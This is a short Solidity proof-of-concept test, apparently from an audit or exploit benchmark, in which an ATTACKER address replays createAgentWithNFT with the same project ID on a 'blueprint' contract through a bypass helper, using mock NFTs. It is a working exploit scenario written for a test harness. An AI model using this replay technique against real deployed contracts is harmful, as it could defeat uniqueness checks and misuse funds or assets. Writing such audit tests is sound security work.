// SPDX-License-Identifier: UNLICENSED
pragma solidity ^0.8.26;

import "./ExhibitHarness.sol";
import "../MockERC721.sol";

contract Exploit_96_L01_r1 is ExhibitHarness {
    address internal constant ATTACKER = address(0xBEEF);
    MockERC721 internal nft;

    function _setup() private {
        blueprint.addWhitelistAddress(ATTACKER);
        nft = new MockERC721();
        blueprint.setNFTContractAddress(address(nft));
        nft.mint(ATTACKER, 1);
        nft.mint(ATTACKER, 2);
    }

    function exploit() internal override {
        _impact("token_decimals", 18);
        _setup();

        bytes32 pid = keccak256("same-project");

        vm.prank(ATTACKER);
        bytes32 req1 = blueprint.createAgentWithNFT(pid, "proposal1", address(0), "url1", 1);
        assertTrue(req1 != bytes32(0), "first create failed");

        bytes memory data = abi.encodeWithSelector(
            blueprint.createAgentWithNFT.selector,
            pid,
            "proposal2",
            address(0),
            "url2",
            2
        );

        vm.prank(ATTACKER);
        bool ok = _bypass("sameProjectIdReplay", address(blueprint), data);
        assertTrue(ok, "same projectId replay failed");
    }
}
